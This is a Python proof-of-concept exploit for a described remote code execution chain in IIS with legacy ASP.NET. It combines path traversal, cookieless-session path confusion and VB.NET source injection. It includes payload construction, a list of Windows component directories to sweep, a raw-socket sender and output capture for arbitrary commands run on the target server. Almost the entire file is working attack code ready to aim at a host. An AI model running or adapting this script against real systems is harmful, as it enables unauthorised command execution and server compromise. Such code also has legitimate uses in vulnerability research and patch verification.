#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS / CVE-2026-142748 reflected-RCE PoC
============================================
Target preconditions:
  - IIS + ASP.NET Framework, targetFramework < 4.6.2 (legacy path handling)
  - HTTP.sys UrlSegmentMaxLength not raised (default 260 decoded chars)
  - A VB.NET (or language-less) aspx reachable under WinSxS (present on stock Windows)

How the three gadgets chain:
  A. Legacy triple-dot traversal `...` bypasses IsSuspiciousPhysicalPath
  B. Cookieless `/(X(A))/` + `..?\\..` confuses path and query, smuggling `\\..`
     into PathInfo
  C. VB.NET `#ExternalSource("filename")` is not escaped, so U+201D / U+2028
     break out and inject code
  The injection lands in `Shared Sub New` (.cctor), which runs before the
  PathInfo exception is thrown.

Output capture:
  The injected VB uses CreateObject("WScript.Shell").Exec(cmd) and writes
  StdOut.ReadAll() straight into the response body. COM is used because the
  type name is short enough to fit the URL segment budget.

Usage:
  python3 nemesiis_rce.py --host <TARGET_HOST> --cmd whoami
  python3 nemesiis_rce.py --host <TARGET_HOST> --cmd "ipconfig" --winsxs <dir>
  python3 nemesiis_rce.py --host http://<TARGET_HOST> --header-cmd --cmd "cmd /c dir C:\\Users"

Limits:
  - The injection lives in a URL segment, so it must not contain '/'
    (%2F decodes to a path separator and yields 404). Commands that need
    slashes should use --header-cmd, a slash-free equivalent, or a .bat file.
  - The decoded segment must be <= 255 bytes (HTTP.sys UrlSegmentMaxLength).
  - Shared Sub New runs once per compilation unit, so every request needs a
    different virtual path (handled here by random padding plus retry).
"""
import argparse
import random
import socket
import ssl
import string
import sys
import time
import urllib.parse

LS = chr(0x2028)  # U+2028 LINE SEPARATOR -> VB newline
LQ = chr(0x201C)  # U+201C LEFT DOUBLE QUOTATION MARK -> VB string quote
RQ = chr(0x201D)  # U+201D RIGHT DOUBLE QUOTATION MARK -> breaks out of #ExternalSource

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The directory name depends on the .NET Framework build, the Windows
# version and the architecture. A 64-bit Windows carries the x86 component as
# well, so the amd64 and ARM64 names come last, as a fallback.
#
# Layout: {arch}_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_{ver}_none_{hash}
#   - arch : match the *app pool*, not the OS -- a 32-bit pool on an x64 host
#            uses the x86 tree
#   - ver  : System.Web assembly version; advances with .NET Framework updates
#   - hash : derived from the directory contents; cannot be computed, only
#            enumerated
#
# The list is a best-effort starting point, not an exhaustive mapping. If none
# match, enumerate on the target with
#   dir C:\Windows\WinSxS\*aspnet_webadmin*
# and pass the result via --winsxs. PRs adding verified entries are welcome.
DEFAULT_WINSXS = [
    # x86. Windows Server 2019 and 2016, in-box .NET Framework (tested on VMs installed
    # from Microsoft's evaluation media)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022, in-box .NET Framework 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025, in-box 4.8.1 (tested on a VM installed from Microsoft's evaluation
    # media; Windows 11 LTSC 2024 carries the same component)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11, in-box 4.8.1 (name from Microsoft's media; not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016 and later (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64, the same builds. Windows Server 2019, 2016, 2022 and 2025 in-box were tried on
    # VMs; the rest were read from Microsoft's media and installers (not tested here)
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  # 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  # 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  # 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  # 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Windows 11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  # 4.6.2
    # ARM64: Windows 11 on ARM64 (in-box 4.8.1) and the 4.8.1 offline installer, read from
    # Microsoft's media and installer (not tested here: no ARM64 system was available)
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]


def enc(s: str) -> str:
    """URL-encode only what is necessary, to keep the segment as short as possible."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


def build_payload(cmd: str, winsxs: str, uniq: str = "", from_header: bool = False) -> str:
    """Build the full request path.

    uniq: random letters placed before the injection segment. Shared Sub New
          (.cctor) runs once per compilation unit, so each request needs a
          different virtual path to force a recompile. A fixed length with
          random content avoids collisions without blowing the segment budget.
          The cookieless token (X(...)) is stripped and cannot be used for this.

    from_header: read the command from the X-Cmd header instead, bypassing both
                 the segment length limit and the no-slash restriction.

    Note: the decoded injection segment must be <= 255 bytes
    (HTTP.sys UrlSegmentMaxLength).
    """
    exec_src = (
        "HttpContext.Current.Request.Headers(" + LQ + "X-Cmd" + RQ + ")"
        if from_header else LQ + cmd + RQ
    )
    vb = LS.join([
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + exec_src + ")",
        "r.Write(o.StdOut.ReadAll()):r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ])
    return (
        "/(X(A))/" + uniq + enc(vb)
        + "/.../.../.../.../.../.../.../.../Windows/WinSxS/" + winsxs
        + "/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/"
        + "..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x"
    )


def parse_target(target: str, port_arg=None):
    """Parse --host. Accepts:
        10.0.0.1
        <TARGET_HOST>:8080
        http://<TARGET_HOST>
        https://example.com:8443
    Returns (scheme, host, port, host_header).
    """
    t = target.strip()
    scheme = "http"
    if "://" in t:
        scheme, _, t = t.partition("://")
        scheme = scheme.lower()
    # Drop any path component.
    t = t.split("/", 1)[0]
    if t.startswith("["):                      # IPv6 literal
        host, _, rest = t[1:].partition("]")
        port = int(rest[1:]) if rest.startswith(":") else None
    elif t.count(":") == 1:
        host, _, p = t.partition(":")
        port = int(p) if p else None
    else:
        host, port = t, None
    if port is None:
        port = port_arg if port_arg is not None else (443 if scheme == "https" else 80)
    host_header = host if port == (443 if scheme == "https" else 80) else "%s:%d" % (host, port)
    return scheme, host, port, host_header


def send(host: str, port: int, path: str, proxy: str = None, timeout: float = 30,
         extra_headers=None, scheme: str = "http", host_header: str = None):
    """Send over a raw socket to avoid any client-side URL normalization.

    For scheme=https this opens a TLS connection with certificate verification
    disabled (verify=false).
    """
    if host_header is None:
        host_header = host
    default_port = 443 if scheme == "https" else 80
    if proxy:
        # Accept "127.0.0.1:8080" or "http://127.0.0.1:8080".
        pclean = proxy.strip()
        if "://" in pclean:
            pclean = pclean.split("://", 1)[1]
        pclean = pclean.split("/", 1)[0]
        ph, _, pp = pclean.rpartition(":")
        target_host, target_port = ph, int(pp or 80)
        # Use absolute-URI when talking to a proxy.
        netloc = host if port == default_port else "%s:%d" % (host, port)
        request_target = "%s://%s%s" % (scheme, netloc, path)
    else:
        target_host, target_port = host, port
        request_target = path

    lines = [
        "GET %s HTTP/1.1" % request_target,
        "Host: %s" % host_header,
        "User-Agent: Mozilla/5.0",
        "Connection: close",
    ]
    for h in (extra_headers or []):
        lines.append(h)
    raw = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")

    s = socket.create_connection((target_host, target_port), timeout=timeout)
    if proxy and scheme == "https":
        # For an HTTPS target, establish a CONNECT tunnel first, then wrap TLS.
        # CONNECT uses authority-form and the port is mandatory -- omitting
        # ":443" makes some proxies answer 200 without actually opening a tunnel.
        connect_host = "%s:%d" % (host, port)
        s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n"
                   % (connect_host, connect_host)).encode("latin-1"))
        hdr = b""
        while b"\r\n\r\n" not in hdr:
            d = s.recv(4096)
            if not d:
                break
            hdr += d
        if b" 200 " not in hdr.split(b"\r\n")[0]:
            s.close()
            raise RuntimeError("proxy CONNECT failed: %r" % hdr.split(b"\r\n")[0])
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
        # Inside the tunnel, switch to origin-form.
        raw = ("\r\n".join(["GET %s HTTP/1.1" % path] + lines[1:])
               + "\r\n\r\n").encode("latin-1")
    elif scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    s.sendall(raw)
    buf = b""
    while True:
        try:
            d = s.recv(65536)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    s.close()
    return buf.decode("latin-1", "replace")


def dechunk(resp: str) -> str:
    """Strip HTTP headers and chunked framing, returning the body."""
    if "\r\n\r\n" not in resp:
        return ""
    head, body = resp.split("\r\n\r\n", 1)
    if "transfer-encoding: chunked" in head.lower():
        out, pos = [], 0
        while pos < len(body):
            eol = body.find("\r\n", pos)
            if eol < 0:
                break
            try:
                n = int(body[pos:eol].strip(), 16)
            except ValueError:
                break
            if n == 0:
                break
            out.append(body[eol + 2:eol + 2 + n])
            pos = eol + 2 + n + 2
        return "".join(out)
    return body


def main():
    ap = argparse.ArgumentParser(description="NemesIIS (CVE-2026-142748) reflected RCE")
    ap.add_argument("--host", required=True,
                    help="target: IP, host:port, or full URL (http:// / https://)")
    ap.add_argument("--port", type=int, default=None,
                    help="override port (default by scheme: http=80, https=443)")
    ap.add_argument("--cmd", default="whoami")
    ap.add_argument("--winsxs", action="append", default=None,
                    help="WinSxS aspnet_webadmin directory name (repeatable); "
                         "defaults to the built-in list of known builds")
    ap.add_argument("--arch", choices=["x86", "amd64", "arm64", "all"], default="all",
                    help="restrict the built-in list by architecture (default: all). "
                         "Match the app pool, not the OS -- a 32-bit pool on an x64 "
                         "host needs x86")
    ap.add_argument("--delay", type=float, default=0.0,
                    help="seconds to sleep between candidates (default 0)")
    ap.add_argument("--proxy", default=None,
                    help="raw proxy host:port (uses absolute-URI / CONNECT)")
    ap.add_argument("--header-cmd", action="store_true",
                    help="read the command from the X-Cmd header (no length or slash limit)")
    ap.add_argument("--uniq-len", type=int, default=6,
                    help="random padding length for the virtual path (default 6, 52^6 combos)")
    ap.add_argument("--url-encode-only", action="store_true",
                    help="print the payload only, do not send")
    args = ap.parse_args()

    scheme, host, port, host_header = parse_target(args.host, args.port)
    sys.stderr.write("[*] target: %s://%s:%d\n" % (scheme, host, port))

    if args.header_cmd and not args.url_encode_only:
        extra = ["X-Cmd: " + args.cmd]
        sys.stderr.write("[*] command is passed via the X-Cmd header (no length limit)\n")
    else:
        extra = []

    winsxs_list = args.winsxs or [
        w for w in DEFAULT_WINSXS
        if args.arch == "all" or w.startswith(args.arch + "_")
    ]
    if not winsxs_list:
        sys.stderr.write("[!] no WinSxS candidates for arch=%s\n" % args.arch)
        sys.exit(1)
    if not args.winsxs:
        sys.stderr.write("[*] trying %d built-in WinSxS candidate(s), arch=%s\n"
                         % (len(winsxs_list), args.arch))

    # Try each known WinSxS build first; the first one that answers 200 wins.
    total = len(winsxs_list)
    for idx, ws in enumerate(winsxs_list):
        if idx and args.delay:
            time.sleep(args.delay)
        # .cctor runs once per compilation unit: hitting an already-compiled
        # virtual path returns 500. Fixed-length random padding makes a repeat
        # very unlikely, so one attempt per candidate is usually enough.
        uniq = "".join(random.choices(string.ascii_letters, k=args.uniq_len))
        path = build_payload(args.cmd, ws, uniq, args.header_cmd)
        seg = path.split("/")[2]
        sys.stderr.write("[*] [%d/%d] winsxs=%s seg_enc=%d seg_dec=%d\n"
                         % (idx + 1, total, ws.split("_none_")[0], len(seg),
                            len(urllib.parse.unquote(seg))))
        if args.url_encode_only:
            print(path)
            continue
        resp = send(host, port, path, args.proxy, extra_headers=extra,
                    scheme=scheme, host_header=host_header)
        status = resp.split("\r\n")[0] if resp else "(no response)"
        body = dechunk(resp)
        if "200" in status and body.strip():
            sys.stderr.write("[*] %s (uniq=%s)\n" % (status, uniq))
            if total > 1:
                sys.stderr.write(
                    "[*] matched candidate %d/%d -- next time skip the sweep:\n"
                    "    --winsxs %s\n" % (idx + 1, total, ws))
            sys.stderr.write("[*] --- command output ---\n")
            sys.stderr.flush()
            sys.stdout.write(body)
            sys.stdout.flush()
            return
        sys.stderr.write("[*] %s, next\n" % status)

    sys.stderr.write("[!] all %d WinSxS candidates failed\n" % total)
    sys.exit(1)


if __name__ == "__main__":
    main()
